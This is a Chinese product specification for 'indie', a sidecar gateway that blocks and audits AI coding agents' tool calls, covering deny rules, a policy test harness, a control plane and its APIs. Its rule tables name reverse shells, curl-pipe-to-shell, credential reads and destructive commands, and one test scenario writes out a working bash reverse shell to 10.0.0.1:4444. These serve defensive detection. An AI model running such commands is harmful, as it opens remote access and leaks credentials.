# indie 企业级产品规格文档

> 版本：v0.4.0 → v1.0.0 完整实现路径
> 最后更新：2026-04-16

---

## 一、产品定义

### 1.1 产品定位

indie 是部署在开发者本地的 AI Agent 安全网关（Sidecar），通过拦截 AI 工具（Claude Code、Cursor、MCP Server 等）的工具调用和网络请求，实现：

- **安全管控**：阻止 AI 执行危险操作（删除文件、反弹 shell、外传凭证）
- **审计合规**：记录所有 AI 行为的完整链路
- **成本治理**：控制 AI API 调用预算

### 1.2 架构概览

```
开发者终端
├── indie sidecar（拦截层）
│   ├── stdin/stdout 拦截（MCP/tool call）
│   ├── HTTP 代理拦截
│   └── HTTPS CONNECT 代理（可选 MITM）
│
企业内网/云端
└── indie control-plane（控制面）
    ├── 策略管理与下发
    ├── 审计汇总与分析
    ├── 成本聚合
    └── 合规报表
```

### 1.3 核心概念

| 概念 | 定义 |
|------|------|
| Sidecar | 部署在开发者本地的 indie 进程，拦截 AI Agent 流量 |
| Control Plane | 集中管理服务，管理所有 sidecar 实例 |
| Policy | 安全策略，包含 DENY/APPROVE/ALLOW 规则 |
| Audit Event | 一次拦截/放行的完整记录 |
| Subject | User + Device 联合体，标识一次操作来源 |
| Session | 一次 AI 对话会话，包含多个 tool call |
| Triad | Payload(A) + Resource(B) + Egress(C) 三维风险评分 |

---

## 二、阶段一：Sidecar 完善（当前 - 4 周）

### 2.1 策略规则扩充

#### 2.1.1 现状问题

当前 `policy.default.yaml` 仅 4 条规则，实际开发中大量危险操作未被覆盖。

#### 2.1.2 需要新增的规则类别

**类别 A：文件系统破坏**

| 场景 | 正则模式 | 优先级 |
|------|---------|--------|
| 递归删除 | `\brm\s+(-[a-zA-Z]*r[a-zA-Z]*f|[a-zA-Z]*f[a-zA-Z]*r)\b` | P0 DENY |
| 格式化磁盘 | `\bmkfs\b` | P0 DENY |
| 覆写关键文件 | `>\s*(/etc/[^/]+|~/.ssh/authorized_keys|~/.bashrc|~/.zshrc)` | P0 DENY |
| 修改文件权限为全开 | `\bchmod\s+777\b` | P0 DENY |
| 修改文件所有者为 root | `\bchown\s+.*root` | P1 DENY |
| 强制 git push | `\bgit\s+push\s+--force` | P1 APPROVE |

**类别 B：代码/数据泄露**

| 场景 | 正则模式 | 优先级 |
|------|---------|--------|
| 读取 SSH 私钥 | `cat\s+~/.ssh/id_rsa` | P0 DENY |
| 读取 AWS 凭证 | `cat\s+~/.aws/credentials` | P0 DENY |
| 读取环境变量文件 | `cat\s+\.env` | P1 APPROVE |
| 打包敏感目录 | `\btar\b.*(\.ssh|\.aws|\.env)` | P0 DENY |
| 外传到未知域名 | `curl.*https?://[^\s]+` + 域名不在白名单 | Triad C |
| 使用 pastebin 类服务 | `curl.*pastebin|hastebin|dpaste` | P1 DENY |

**类别 C：权限提升**

| 场景 | 正则模式 | 优先级 |
|------|---------|--------|
| 反弹 shell | `(/dev/tcp/|nc\s+-e|mkfifo.*\|.*sh|socat\s)` | P0 DENY |
| 管道执行 | `(curl|wget)[^\n|]*\|[^\n]*(sh|bash|python|node|zsh)` | P0 DENY |
| 混淆执行 | `base64\s+-d.*\|.*(sh|bash|python)` | P0 DENY |
| 动态库劫持 | `\bLD_PRELOAD\b` | P0 DENY |
| 动态执行代码 | `\bpython3?\s+-c\b` | P1 DENY |
| 提权命令 | `\bsudo\b|\bsu\s+root\b` | P1 APPROVE |

**类别 D：持久化**

| 场景 | 正则模式 | 优先级 |
|------|---------|--------|
| 写入 crontab | `crontab\s+-` | P1 DENY |
| 修改启动项 | `(\.bashrc|\.zshrc|\.profile).*echo.*>>` | P1 DENY |
| 安装 systemd 服务 | `systemctl\s+(enable|start)` | P1 APPROVE |
| 修改 hosts | `echo.*>>\s*/etc/hosts` | P1 DENY |

**类别 E：数据库操作**

| 场景 | 正则模式 | 优先级 |
|------|---------|--------|
| 删除表 | `\bdrop\s+table\b` | P0 DENY |
| 删除数据库 | `\bdrop\s+database\b` | P0 DENY |
| 清空表 | `\btruncate\s+table\b` | P1 DENY |
| 批量删除 | `\bdelete\s+from\s+\w+\s+where\s+1\s*=\s*1` | P0 DENY |
| 修改生产数据 | `\bupdate\s+\w+\s+set\b` | P1 APPROVE |

#### 2.1.3 实施步骤

1. 在 `policy.default.yaml` 中补充上述规则
2. 为每个规则编写测试用例（`internal/policy/engine_test.go`）
3. 验证误报率 < 5%（使用现有 `make check-full`）

#### 2.1.4 测试要求

每个新增规则必须包含：
- 正例：能拦截的目标 payload
- 反例：正常开发操作不应被拦截
- 绕过测试：常见的绕过方式（空格变体、大小写、编码）

### 2.2 规则验证工具

#### 2.2.1 命令设计

```bash
# 验证策略文件语法
indie policy validate --file policy.default.yaml

# 用内置攻击场景测试策略覆盖率
indie policy test --file policy.default.yaml

# 用自定义 payload 测试
indie policy test --file policy.default.yaml --payload "rm -rf /tmp"
```

#### 2.2.2 `indie policy validate` 实现

**文件位置**：`cmd/indie/policy.go`

**功能**：
1. 解析 YAML，检查必填字段（id、action、match）
2. 编译所有正则表达式，报告语法错误
3. 检查规则冲突（同一条 payload 被多条规则匹配但 action 不同）
4. 检查规则冗余（被其他规则完全覆盖的规则）
5. 输出验证报告

**输出格式**：
```
Policy Validation Report
========================
File: policy.default.yaml
Rules: 24
  ✓ Valid: 22
  ✗ Errors: 2
    - SEC-010: invalid regex "rm\s+-rf\b" (unmatched closing bracket)
    - SEC-015: redundant rule (fully covered by SEC-001)
Warnings:
  - SEC-008: low specificity regex ".*" may cause false positives
```

#### 2.2.3 `indie policy test` 实现

**内置攻击场景库**：`internal/policy/testdata/scenarios.yaml`

场景文件格式：
```yaml
scenarios:
  - name: "反弹 shell - bash"
    payload: |
      {"method": "tools/call", "params": {"cmd": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}}
    expect: DENY
    reason: "SEC-P0-REVERSE-SHELL"

  - name: "读取 .env 文件"
    payload: |
      {"method": "tools/call", "params": {"cmd": "cat .env"}}
    expect: APPROVE
    reason: "SEC-TRIAD-R3"
```

**执行逻辑**：
1. 加载策略文件
2. 遍历每个场景
3. 用 policy engine 评估 payload
4. 对比实际决策与期望决策
5. 输出覆盖率报告

**输出格式**：
```
Policy Test Report
==================
Scenarios: 24
  ✓ Matched: 20
  ✗ Missed: 4
  - "删除表（小写变体）": DROP TABLE users → ALLOW (expected DENY)
  - "读取 AWS 凭证": cat ~/.aws/credentials → ALLOW (expected DENY)

Coverage by category:
  文件系统破坏: 5/5 (100%)
  代码泄露:     4/6 (67%)
  权限提升:     6/8 (75%)
  持久化:       3/3 (100%)
  数据库操作:   2/2 (100%)
```

#### 2.2.4 实施步骤

1. 在 `cmd/indie/` 下新增 `policy.go`，实现两个子命令
2. 在 `internal/policy/` 下新增 `validator.go`（验证逻辑）
3. 创建 `internal/policy/testdata/scenarios.yaml`（场景库）
4. 在 `Makefile` 中添加 `make policy-test` 目标

### 2.3 Sidecar 性能基线

#### 2.3.1 性能指标要求

| 指标 | 目标值 | 测试方法 |
|------|--------|---------|
| P0 拦截延迟 | < 10ms | `internal/policy/engine_test.go` Benchmark |
| Triad 评分延迟 | < 5ms | Benchmark |
| 内存占用 | < 50MB | `make load-baseline` + pprof |
| 并发 session 支持 | > 100 | `internal/session/` 压力测试 |
| 审计写入延迟 | < 2ms | SQLite WAL 模式基准 |

#### 2.3.2 实施步骤

1. 补充 Benchmark 测试（现有 `engine_test.go` 需补充）
2. 修复 `internal/runner/` 中可能的性能瓶颈
3. 在 `Makefile` 中添加 `make perf-baseline` 目标
4. 记录基线数据到 `docs/PERFORMANCE_BASELINE.md`

### 2.4 配置管理重构（DB 化）

#### 2.4.1 现状问题

当前配置使用 `indie.yaml` 文件：
- 配置变更没有历史版本，无法回滚
- 配置文件损坏就丢失全部配置
- Dashboard 修改配置需要原子写入文件，存在竞态风险
- 控制面场景下，远程配置下发与本地文件不一致

#### 2.4.2 新方案：配置存 SQLite

**启动流程变更：**
```
旧流程：启动 → 加载 indie.yaml → 内存 config
新流程：启动 → 加载 SQLite → 内存 config → 热重载
```

**数据库表结构：**
```sql
-- 当前配置（key-value 存储）
CREATE TABLE configurations (
    key         TEXT PRIMARY KEY,
    value       TEXT NOT NULL,          -- JSON 编码的值
    updated_at  INTEGER NOT NULL,       -- Unix timestamp
    updated_by  TEXT                     -- 'dashboard' | 'control_plane' | 'system'
);

-- 配置变更历史
CREATE TABLE configuration_history (
    id          INTEGER PRIMARY KEY AUTOINCREMENT,
    key         TEXT NOT NULL,
    old_value   TEXT,
    new_value   TEXT NOT NULL,
    changed_at  INTEGER NOT NULL,
    changed_by  TEXT,
    reason      TEXT
);

CREATE INDEX idx_config_history_key ON configuration_history(key, changed_at);
```

**内存运行时配置：**
```go
// internal/config/runtime.go
type RuntimeConfig struct {
    mu       sync.RWMutex
    values   map[string]any
    db       *sql.DB
    watchers []func(key string, oldVal, newVal any)
}

func (rc *RuntimeConfig) Get(key string) any { ... }
func (rc *RuntimeConfig) Set(key string, value any, reason string) error {
    // 1. 开启事务写 DB（configurations + configuration_history）
    // 2. 更新内存 values
    // 3. 触发 watchers（通知相关模块热重载）
}
func (rc *RuntimeConfig) OnChange(key string, fn func(old, new any)) { ... }
func (rc *RuntimeConfig) History(key string, limit int) []HistoryRecord { ... }
func (rc *RuntimeConfig) Rollback(key string, historyID int) error { ... }
```

**首次启动种子逻辑：**
- 如果 `configurations` 表为空，从 `indie.yaml` 导入所有配置作为初始种子
- 如果表已有数据，跳过 YAML 文件，直接从 DB 加载
- `indie.yaml` 保留作为离线恢复/初始化的 fallback

#### 2.4.3 Dashboard Settings 改造

现有 `handleSettings` 的流程：
```
POST /api/settings → settingsSet(changes) → 原子写入 indie.yaml → 进程内重载
```

改为：
```
POST /api/settings → RuntimeConfig.Set(key, value, reason) → 
                     写 DB → 更新内存 → 触发 watchers → 
                     返回 applied_runtime_fields / restart_required_fields
```

新增 API：
```
GET  /api/settings/history?key=approval.timeout_seconds&limit=20
  Response: [{ id, key, old_value, new_value, changed_at, changed_by, reason }]

POST /api/settings/rollback
  Body: { "key": "approval.timeout_seconds", "history_id": 5 }
  Response: { "ok": true, "restored_value": 300 }
```

#### 2.4.4 配置分类与热重载映射

| 配置路径 | 热更新 | 所属模块 | Watcher 回调 |
|---------|--------|---------|-------------|
| `mode` | ✅ | runner | 切换运行模式 |
| `fail_strategy` | ✅ | runner | 切换故障策略 |
| `policy_file` | ❌ 需重启 | policy | — |
| `approval.timeout_seconds` | ✅ | approval | 更新超时值 |
| `approval.webhook_url` | ✅ | approval | 更新 webhook 目标 |
| `semantic.*` | ✅ | semantic | 更新语义引擎参数 |
| `cost.*` | ✅ | cost | 更新成本阈值 |
| `channels.*` | ❌ 需重启 | channel | — |
| `audit.*` | ❌ 需重启 | audit | — |
| `console.listen` | ❌ 需重启 | dashboard | — |
| `enterprise.*` | 部分 ✅ | enterprise | 控制面连接参数 |

#### 2.4.5 为控制面做准备

当控制面存在后，配置同步流程：
```
控制面下发策略 → Sidecar WS 接收 → 写入本地 configurations 表 → 
                RuntimeConfig 更新内存 → 触发 watchers
```

Sidecar 离线时：
- 本地 configurations 表继续使用
- 控制面恢复后，以控制面版本为准，冲突时控制面覆盖本地

#### 2.4.6 实施步骤

1. 在 `internal/config/` 下新增 `runtime.go`（RuntimeConfig 实现）
2. 新增 `internal/config/store.go`（SQLite 存储层）
3. 修改 `internal/dashboard/server.go` 的 Settings handler 调用 RuntimeConfig
4. 修改启动流程：init DB → load config → migrate YAML seed → start services
5. 新增 API：`/api/settings/history`、`/api/settings/rollback`
6. 添加集成测试：配置变更热生效 + 历史查询 + 回滚

### 2.5 Sidecar 稳定性

### 2.5 Sidecar 稳定性

#### 2.5.1 故障场景处理

| 故障 | 当前行为 | 期望行为 |
|------|---------|---------|
| 子进程异常退出 | 跟随退出 | 记录审计 + 优雅退出 |
| 策略文件被删除 | 报错退出 | 使用内存中最后一次有效策略 |
| 策略文件格式错误 | 报错退出 | 拒绝加载，继续使用旧策略 + Dashboard 告警 |
| SQLite 文件损坏 | 报错退出 | 自动重建 + 告警 |
| 控制面断连 | 无感知（当前未实现） | 本地缓存策略继续运行，审计本地缓冲 |

#### 2.5.2 实施步骤

1. 补充 `internal/config/` 的故障恢复逻辑
2. 在 `internal/policy/engine` 中增加策略热加载失败 fallback
3. 补充集成测试覆盖这些场景（`internal/integration/`）

---

## 三、阶段二：控制面单机版（4 - 8 周）

### 3.1 控制面架构设计

#### 3.1.1 技术选型

| 组件 | 选择 | 理由 |
|------|------|------|
| 语言 | Go 1.23 | 与 sidecar 一致，团队技术栈统一 |
| HTTP 框架 | 标准库 net/http | 无外部依赖，够用 |
| WebSocket | 自实现（复用 sidecar wsclient 逻辑） | 无第三方依赖 |
| 存储 | SQLite（MVP）→ PostgreSQL（阶段四） | MVP 零依赖，后期可替换 |
| 配置 | YAML 文件 | 简单，后期可接 etcd |

#### 3.1.2 目录结构

```
cmd/control-plane/
    main.go                    # 入口
    server.go                  # HTTP 服务启动
    routes.go                  # 路由注册

internal/cp/
    api/                       # HTTP API handlers
        sidecar.go             # Sidecar 注册/心跳/状态
        policy.go              # 策略 CRUD + 下发
        audit.go               # 审计接收 + 查询
        auth.go                # Token 鉴权
    store/                     # 数据持久层
        models.go              # 数据模型
        sqlite.go              # SQLite 实现（阶段四抽象接口）
        migrations/            # 数据库迁移脚本
    wsgw/                      # WebSocket 网关
        gateway.go             # WS 连接管理
        session.go             # Sidecar 会话
        heartbeat.go           # 心跳检测
        push.go                # 策略推送
    policy/                    # 策略管理
        manager.go             # 策略版本控制
        signer.go              # 策略签名
        template.go            # 预置策略模板
    audit/                     # 审计处理
        receiver.go            # 批量接收
        analyzer.go            # 审计分析（阶段五）
    event/                     # 事件总线
        bus.go                 # 进程内事件分发
    config/                    # 控制面配置
        config.go
        config.yaml

deploy/
    docker-compose.yml         # 一键启动
    Dockerfile.control-plane
```

### 3.2 数据模型设计

#### 3.2.1 数据库表结构（SQLite MVP）

```sql
-- Sidecar 实例注册
CREATE TABLE sidecars (
    id              TEXT PRIMARY KEY,     -- device_id + user_email
    device_id       TEXT NOT NULL,
    user_email      TEXT NOT NULL,
    repo            TEXT,
    agent_binary    TEXT,
    version         TEXT NOT NULL,         -- sidecar 版本
    status          TEXT NOT NULL DEFAULT 'offline',  -- online/offline/stale
    last_heartbeat  INTEGER NOT NULL,      -- Unix timestamp
    connected_at    INTEGER,
    policy_version  INTEGER,               -- 当前生效的策略版本
    created_at      INTEGER NOT NULL,
    updated_at      INTEGER NOT NULL
);

-- 策略版本管理
CREATE TABLE policies (
    id              INTEGER PRIMARY KEY AUTOINCREMENT,
    version         INTEGER NOT NULL UNIQUE,
    yaml_content    TEXT NOT NULL,
    signature       TEXT NOT NULL,          -- JWS 签名
    kid             TEXT NOT NULL,          -- 签名密钥 ID
    alg             TEXT NOT NULL DEFAULT 'Ed25519',
    jti             TEXT NOT NULL UNIQUE,   -- 防重放
    issued_at       INTEGER NOT NULL,
    expire_at       INTEGER,
    created_by      TEXT,                   -- 操作人
    status          TEXT NOT NULL DEFAULT 'active',  -- active/rolled_back
    rollback_from   INTEGER,                -- 如果是回滚，指向被回滚的版本
    created_at      INTEGER NOT NULL
);

-- 策略灰度（阶段五）
CREATE TABLE policy_rollouts (
    id              INTEGER PRIMARY KEY AUTOINCREMENT,
    policy_version  INTEGER NOT NULL REFERENCES policies(version),
    target_label    TEXT,                   -- 目标 sidecar 标签
    percentage      INTEGER NOT NULL,       -- 灰度比例 0-100
    status          TEXT NOT NULL DEFAULT 'pending',  -- pending/running/completed/aborted
    created_at      INTEGER NOT NULL
);

-- 审计事件（MVP 用 SQLite，阶段四迁 PostgreSQL）
CREATE TABLE audit_events (
    id              INTEGER PRIMARY KEY AUTOINCREMENT,
    event_hash      TEXT NOT NULL UNIQUE,
    event_uuid      TEXT,
    sidecar_id      TEXT NOT NULL REFERENCES sidecars(id),
    timestamp       INTEGER NOT NULL,
    subject         TEXT NOT NULL,          -- user@device
    action          TEXT NOT NULL,          -- tool call 名称
    target_class    TEXT,                   -- FILE/EXEC/EGRESS/DB
    decision        TEXT NOT NULL,          -- ALLOW/DENY/APPROVE
    reason_hash     TEXT,                   -- 决策原因哈希
    risk_score      INTEGER,                -- 风险评分
    raw_args        TEXT,                   -- 原始参数（本地留存）
    session_id      TEXT,
    repo            TEXT,
    created_at      INTEGER NOT NULL
);

-- 索引
CREATE INDEX idx_audit_sidecar ON audit_events(sidecar_id, timestamp);
CREATE INDEX idx_audit_decision ON audit_events(decision, timestamp);
CREATE INDEX idx_sidecar_status ON sidecars(status, last_heartbeat);

-- Sidecar 标签（用于策略灰度）
CREATE TABLE sidecar_labels (
    sidecar_id      TEXT NOT NULL REFERENCES sidecars(id),
    label_key       TEXT NOT NULL,
    label_value     TEXT NOT NULL,
    PRIMARY KEY (sidecar_id, label_key)
);
```

### 3.3 API 设计

#### 3.3.1 认证

所有 API 使用 Bearer Token 鉴权：
```
Authorization: Bearer <CONTROL_PLANE_API_TOKEN>
```

Sidecar 使用独立的 Access Token（通过 Token 刷新接口获取）。

#### 3.3.2 Sidecar 管理

```
POST /api/v1/sidecars/register
  Body: {
    "device_id": "...",
    "user_email": "...",
    "repo": "...",
    "agent_binary": "...",
    "version": "0.4.0-p0"
  }
  Response: {
    "sidecar_id": "dev1+user@company.com",
    "access_token": "...",
    "refresh_token": "...",
    "current_policy_version": 5
  }

POST /api/v1/sidecars/:id/heartbeat
  Body: { "version": "0.4.0-p0", "policy_version": 5 }
  Response: {
    "status": "ok",
    "policy_update": {            // 如果有新策略，附带更新指令
      "version": 6,
      "payload": { ... },          // 完整的策略包（签名后）
      "rollback_directive": false
    }
  }

GET /api/v1/sidecars
  Query: ?status=online&limit=100
  Response: [{ sidecar_id, status, last_heartbeat, version, policy_version }]

GET /api/v1/sidecars/:id
  Response: { sidecar 完整信息 + labels }
```

#### 3.3.3 策略管理

```
GET /api/v1/policies
  Response: [{ version, status, created_by, created_at }]

GET /api/v1/policies/:version
  Response: { version, yaml_content, signature, metadata }

POST /api/v1/policies
  Body: { "yaml_content": "..." }
  Response: { "version": 6, "jti": "..." }

POST /api/v1/policies/:version/rollout
  Body: { "target_label": "team:backend", "percentage": 10 }
  Response: { "rollout_id": 1 }

POST /api/v1/policies/:version/rollback
  Response: { "version": 7, "rollback_from": 6 }

GET /api/v1/policies/templates
  Response: [{ name, description, yaml_preview }]

GET /api/v1/policies/templates/:name
  Response: { name, yaml_content }
```

#### 3.3.4 审计接收

```
POST /api/v1/audit/batch
  Body: {
    "records": [
      {
        "event_hash": "...",
        "event_uuid": "...",
        "decision": "DENY",
        "payload": { /* 完整审计事件 */ }
      }
    ]
  }
  Response: {
    "acked_hashes": ["...", "..."]
  }

GET /api/v1/audit
  Query: ?sidecar_id=xxx&decision=DENY&window=24h&limit=100
  Response: [{ event_hash, timestamp, subject, action, decision, risk_score }]

GET /api/v1/audit/export
  Query: ?window=7d&format=ndjson
  Response: NDJSON stream
```

#### 3.3.5 控制面自检

```
GET /api/v1/health
  Response: { "status": "ok", "version": "0.5.0", "sidecars_online": 12 }

GET /api/v1/metrics
  Response: Prometheus 格式指标
```

### 3.4 WebSocket 网关设计

#### 3.4.1 连接生命周期

```
Sidecar                              Control Plane
  |                                      |
  |  --- WS Connect (Bearer Token) --->  |
  |  <--- 101 Switching Protocols ----   |
  |                                      |
  |  --- Heartbeat (ping) ----------->   | (每 30s)
  |  <--- Heartbeat (pong) ----------   |
  |                                      |
  |  <--- policy.update (push) ------   | (控制面主动推送)
  |  --- ACK ----------------------->   |
  |                                      |
  |  --- audit batch (push) --------->  | (批量上报)
  |  <--- ACK ----------------------   |
```

#### 3.4.2 消息格式

Sidecar → Control Plane：
```json
{
  "type": "sidecar.register",
  "payload": { "device_id": "...", "user_email": "..." }
}

{
  "type": "sidecar.heartbeat",
  "payload": { "version": "0.4.0", "policy_version": 5 }
}

{
  "type": "audit.batch",
  "payload": {
    "records": [
      { "event_hash": "...", "payload": {...} }
    ]
  }
}
```

Control Plane → Sidecar：
```json
{
  "type": "policy.update",
  "payload": {
    "alg": "Ed25519",
    "kid": "key-1",
    "version": 6,
    "issued_at": 1713225600,
    "expire_at": 1713312000,
    "jti": "uuid",
    "payload": { "policy_yaml": "..." },
    "signature": "..."
  }
}

{
  "type": "mode.command",
  "payload": {
    "mode": "intercept_only",
    "command": "activate",
    "ttl_seconds": 1800
  }
}
```

#### 3.4.3 实现要点

1. 复用 `internal/enterprise/wsclient.go` 的 WebSocket 帧解析逻辑
2. 在 `internal/cp/wsgw/gateway.go` 实现服务端 WS
3. 连接管理：
   - 维护 `map[sidecar_id]*wsConn`
   - 心跳超时 90s 无响应标记 stale
   - 断连自动重连（sidecar 侧已有退避逻辑）

### 3.5 Sidecar 侧改造

#### 3.5.1 连接控制面

现有 `internal/enterprise/` 模块已有完整的客户端逻辑，需要做的是：

1. 在 `runner.RunExec()` 中启动 ControlLink
2. 注册消息 Dispatcher：
   - `policy.update` → 验签 → 热加载策略
   - `mode.command` → 切换运行模式
3. 将审计事件接入 Outbox.Enqueue
4. 启动 Outbox 定时 flush

#### 3.5.2 配置变更

`indie.yaml` 中已有的 enterprise 配置：
```yaml
enterprise:
    enabled: true
    control_plane:
        url: wss://control-plane.internal:8443/ws
        connect_timeout_seconds: 5
        heartbeat_seconds: 30
        reconnect_base_ms: 1000
        reconnect_max_ms: 30000
    tokens:
        refresh_endpoint: https://control-plane.internal/api/v1/token/refresh
        refresh_token_path: ./.indie_refresh_token
```

只需将 `enabled` 改为 `true`，填写 control plane URL 即可。

### 3.6 控制面 MVP 实施步骤

**第 1 周**：服务端基础框架
- `cmd/control-plane/main.go` 入口
- `internal/cp/config/` 配置加载
- `internal/cp/store/sqlite.go` 数据库初始化
- `POST /api/v1/health` 健康检查

**第 2 周**：Sidecar 管理 API
- 注册/心跳/状态查询
- SQLite 数据模型实现
- Sidecar 在线状态维护（心跳超时检测）

**第 3 周**：WebSocket 网关
- 服务端 WS 握手
- 心跳维护
- Sidecar 会话管理
- `policy.update` 推送

**第 4 周**：策略管理
- 策略 CRUD
- 策略签名（复用 `internal/enterprise/policy_verifier.go` 逻辑）
- 策略版本管理
- Sidecar 接收策略更新

**第 5 周**：审计接收
- 批量接收 API
- 审计入库
- 查询/导出 API
- 与 sidecar outbox 联调

**第 6 周**：联调 + 测试
- sidecar ↔ control-plane 完整链路
- 断连重连测试
- 策略热更新测试
- 审计补传测试

### 3.7 控制面 MVP 配置示例

`deploy/config.yaml`：
```yaml
listen: 0.0.0.0:8443
tls_cert: ""
tls_key: ""
api_token: ""                    # API 访问 Token
db_path: ./control_plane.db     # SQLite 路径
signing_key: ""                  # 策略签名密钥（Ed25519 私钥路径）
heartbeat_timeout_seconds: 90   # 心跳超时
policy_auto_sign: true           # 策略创建时自动签名
```

### 3.8 部署方式

`deploy/docker-compose.yml`：
```yaml
version: "3.8"
services:
  control-plane:
    build:
      context: ..
      dockerfile: deploy/Dockerfile.control-plane
    ports:
      - "8443:8443"
    volumes:
      - cp-data:/data
      - ./config.yaml:/etc/control-plane/config.yaml
    environment:
      - CONTROL_PLANE_API_TOKEN=change-me

volumes:
  cp-data:
```

---

## 四、阶段三：控制面 Dashboard + 策略市场（8 - 12 周）

### 4.1 控制面 Dashboard 设计

#### 4.1.1 前端架构

**决策：复用 Sidecar Dashboard 的前端代码，不重写。**

Sidecar 已有完整的本地 Dashboard（`internal/dashboard/server.go` + `index_html.go`），包含：
- 20+ API 端点
- UI Schema 驱动渲染（`defaultUISchema()`）
- 8 个面板：Overview / Audit Timeline / Traffic Logs / Pending Approvals / Approval History / Semantic Alerts / Cost Analytics / Settings / Operations

控制面 Dashboard 的做法：
1. 提取 `index_html.go` 中的前端代码为独立静态文件
2. 控制面和 Sidecar 共用同一套前端
3. 控制面只需新增专属 API 和对应的前端面板

#### 4.1.2 新增页面结构

```
Dashboard (http://control-plane:8443/)
├── Overview                    # 复用 Sidecar 框架，数据源改为控制面
│   ├── 在线 sidecar 数量        # 新增
│   ├── 侧车版本分布            # 新增
│   ├── 24h 审计事件统计
│   ├── 拦截率趋势图
│   └── 成本概览（团队维度聚合）  # 扩展
├── Sidecars                    # 全新面板
│   ├── 列表（状态/版本/最后心跳/策略版本/用户/仓库）
│   ├── 标签管理
│   └── 单侧车详情（审计历史/成本明细）
├── Policies                    # 全新面板
│   ├── 策略列表（版本/状态/操作人/生效范围）
│   ├── 策略编辑器（YAML + 语法高亮）
│   ├── 版本对比
│   ├── 灰度发布
│   └── 回滚
├── Audit                       # 复用 Sidecar /api/audits 逻辑，扩展跨侧车查询
│   ├── 时间线视图
│   ├── 筛选（sidecar/decision/risk/window/team）
│   └── 导出（NDJSON/CSV）
├── Cost                        # 复用 Sidecar 框架，扩展聚合维度
│   ├── 按团队/项目/用户聚合
│   ├── 预算预警
│   └── 趋势图
└── Settings                    # 复用 Sidecar 框架
    ├── 签名密钥管理
    ├── 预置策略模板
    └── 系统配置
```

#### 4.1.3 前端代码提取计划

当前前端代码嵌在 Go 源码中（`const indexHTML = ...`），需要做：

1. 将 `index_html.go` 中的 HTML/CSS/JS 提取到 `web/dashboard/` 目录
2. 使用 Go 1.23 的 `//go:embed` 嵌入静态文件
3. Sidecar 和控制面共用同一套前端文件
4. 通过 UI Schema 区分 sidecar 模式 vs control-plane 模式

目录结构：
```
web/
  dashboard/
    index.html        # 主页面
    style.css         # 样式（从 index_html.go 提取）
    app.js            # 前端逻辑（从 index_html.go 提取）
  embed.go            //go:embed web/dashboard
```

#### 4.1.4 新增 API

Dashboard 需要的额外 API（仅控制面特有）：
```
GET  /api/v1/dashboard/overview
  Response: {
    "sidecars_online": 12,
    "sidecars_total": 15,
    "sidecar_versions": {"0.4.0": 10, "0.4.1": 5},
    "audit_24h": 15230,
    "deny_rate_24h": 0.03,
    "cost_24h_usd": 45.67,
    "deny_reasons_top3": [...]
  }

GET  /api/v1/dashboard/policy_status
  Response: {
    "current_version": 6,
    "rollout_status": { "version": 6, "deployed": 12, "pending": 3 },
    "last_updated": "..."
  }

GET  /api/v1/sidecars
  Query: ?status=online&team=backend&limit=100
  Response: [{ sidecar_id, status, last_heartbeat, version, policy_version, user_email, repo, labels }]

GET  /api/v1/sidecars/:id
  Response: { sidecar 完整信息 + 最近审计 + 成本明细 }
```

### 4.2 策略市场设计

#### 4.2.1 预置策略模板

`internal/cp/policy/templates/` 目录存放 YAML 模板文件：

**模板 1：互联网开发 - 宽松**
```yaml
name: internet-loose
description: 适合互联网开发团队，宽松策略，仅拦截高危操作
rules:
  - id: SEC-001
    action: DENY
    match:
      field: payload
      regex: "(?i)\\b(rm\\s+-rf|mkfs|chmod\\s+777)\\b"
  - id: SEC-002
    action: DENY
    match:
      field: payload
      regex: "(?i)(/dev/tcp/|nc\\s+-e|mkfifo.*\\|.*\\bsh\\b)"
  # ... 仅 P0 规则
```

**模板 2：互联网开发 - 标准**
```yaml
name: internet-standard
description: 适合互联网开发团队，标准策略，拦截危险操作 + 敏感资源访问
rules:
  # P0 + P1 规则
  # 包含 .env/.ssh/AWS credentials 读取拦截
```

**模板 3：互联网开发 - 严格**
```yaml
name: internet-strict
description: 适合互联网开发团队，严格策略，所有 shell 操作需审批
rules:
  # 全部规则 + shell 工具 APPROVE
```

**模板 4：金融 - 严格**
```yaml
name: finance-strict
description: 适合金融团队，严格管控 + 完整审计
rules:
  # 全部规则 + 数据库操作 DENY + 严格 egress 白名单
```

#### 4.2.2 模板 API

```
GET /api/v1/policies/templates
  Response: [
    { "name": "internet-loose", "description": "...", "rule_count": 7 },
    { "name": "internet-standard", "description": "...", "rule_count": 24 },
    ...
  ]

POST /api/v1/policies/from-template
  Body: { "template": "internet-standard", "custom_rules": [ ... ] }
  Response: { "version": 1, "yaml_content": "..." }
```

### 4.3 规则验证工具（服务端版）

#### 4.3.1 API

```
POST /api/v1/policies/validate
  Body: { "yaml_content": "..." }
  Response: {
    "valid": false,
    "errors": [
      { "rule_id": "SEC-010", "message": "invalid regex" }
    ],
    "warnings": [
      { "rule_id": "SEC-008", "message": "low specificity" }
    ]
  }

POST /api/v1/policies/test
  Body: { "yaml_content": "..." }
  Response: {
    "scenarios_total": 24,
    "scenarios_matched": 20,
    "scenarios_missed": [
      { "name": "删除表（小写变体）", "payload": "DROP TABLE users", "result": "ALLOW" }
    ],
    "coverage_by_category": {
      "文件系统破坏": {"total": 5, "matched": 5},
      ...
    }
  }
```

#### 4.3.2 实现

复用阶段一做的 `indie policy validate/test` 逻辑，在服务端提供 HTTP API。

---

## 五、阶段四：存储抽象 + 外部存储（12 - 16 周）

### 5.1 存储接口定义

```go
// internal/cp/store/interface.go

type PolicyStore interface {
    CreatePolicy(ctx context.Context, p Policy) error
    GetPolicy(ctx context.Context, version int) (Policy, error)
    ListPolicies(ctx context.Context, filter PolicyFilter) ([]Policy, error)
    UpdatePolicyStatus(ctx context.Context, version int, status string) error
}

type SidecarStore interface {
    Register(ctx context.Context, s Sidecar) error
    UpdateHeartbeat(ctx context.Context, id string, ts time.Time) error
    GetSidecar(ctx context.Context, id string) (Sidecar, error)
    ListSidecars(ctx context.Context, filter SidecarFilter) ([]Sidecar, error)
    UpdateStatus(ctx context.Context, id string, status string) error
}

type AuditStore interface {
    BatchInsert(ctx context.Context, events []AuditEvent) error
    Query(ctx context.Context, filter AuditFilter) ([]AuditEvent, error)
    Export(ctx context.Context, filter AuditFilter) (io.ReadCloser, error)
    CountByDecision(ctx context.Context, window time.Duration) (map[string]int, error)
}
```

### 5.2 实现矩阵

| 接口 | 默认实现 | 可选实现 |
|------|---------|---------|
| PolicyStore | SQLite (`sqlite_policy_store.go`) | PostgreSQL (`pg_policy_store.go`) |
